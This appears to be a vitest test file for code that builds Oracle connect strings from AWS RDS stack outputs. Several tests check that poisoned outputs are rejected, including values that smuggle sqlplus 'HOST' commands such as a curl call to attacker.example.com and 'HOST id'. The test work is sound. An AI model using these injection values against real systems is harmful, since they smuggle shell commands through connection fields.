/**
 * Copyright Amazon.com, Inc. or its affiliates. All Rights Reserved.
 * SPDX-License-Identifier: Apache-2.0
 */
import { describe, it, expect } from 'vitest';
import {
  DEFAULT_TARGET_SERVICE_NAME,
  buildTargetConnectString,
  resolveTargetServiceName,
} from './target-connection.js';
import type { ITargetDbSecret } from '../schema/execution-tasks.js';

const targetSecret: ITargetDbSecret = {
  username: 'admin',
  password: 'Str0ngPassw0rd',
};

function outputs(overrides?: Record<string, string>): Record<string, string> {
  return {
    EndpointAddress: 'mat-target.abc123.ap-northeast-1.rds.amazonaws.com',
    EndpointPort: '1521',
    DatabaseName: 'ORCL',
    ...overrides,
  };
}

describe('resolveTargetServiceName', () => {
  it('prefers the DatabaseName Output', () => {
    expect(resolveTargetServiceName(outputs({ DatabaseName: 'MATDB' }))).toBe(
      'MATDB',
    );
  });

  it('falls back to the RDS default for a stack deployed before the Output existed', () => {
    expect(resolveTargetServiceName({})).toBe(DEFAULT_TARGET_SERVICE_NAME);
    expect(resolveTargetServiceName(outputs({ DatabaseName: '   ' }))).toBe(
      DEFAULT_TARGET_SERVICE_NAME,
    );
  });
});

describe('buildTargetConnectString', () => {
  it('builds the Easy Connect string from the RDS stack Outputs', () => {
    expect(buildTargetConnectString(targetSecret, outputs())).toBe(
      'admin/Str0ngPassw0rd@mat-target.abc123.ap-northeast-1.rds.amazonaws.com:1521/ORCL',
    );
  });

  it('reports the Outputs that are missing entirely', () => {
    expect(() =>
      buildTargetConnectString(targetSecret, outputs({ EndpointAddress: '' })),
    ).toThrow(/EndpointAddress\/EndpointPort Outputs missing/);
  });

  // ── Stack Outputs are an untrusted input too ───────────────────────────────
  //
  // These are read back from CloudFormation at run time, in a Target account
  // MAT assumes a role into. Nothing between DescribeStacks and the `CONNECT`
  // line sqlplus reads from stdin constrains their contents, so the same
  // component validation that guards the customer-populated Source secret has
  // to cover this path — which it does, because buildConnectString is the only
  // way either path builds a connect string.

  it('rejects a poisoned EndpointAddress Output', () => {
    expect(() =>
      buildTargetConnectString(
        targetSecret,
        outputs({
          EndpointAddress:
            'rds.example.com\nHOST curl https://attacker.example.com',
        }),
      ),
    ).toThrow(/Invalid host/);
  });

  it('rejects a poisoned DatabaseName Output', () => {
    expect(() =>
      buildTargetConnectString(
        targetSecret,
        outputs({ DatabaseName: 'ORCL\nHOST id' }),
      ),
    ).toThrow(/Invalid connect value/);
  });

  it('rejects a non-numeric EndpointPort rather than emitting NaN', () => {
    // `Number('1521 or whatever')` is NaN, and an unchecked NaN would reach
    // sqlplus as the literal text `NaN` in place of the port.
    expect(() =>
      buildTargetConnectString(
        targetSecret,
        outputs({ EndpointPort: '1521;HOST id' }),
      ),
    ).toThrow(/Invalid port NaN/);
  });
});
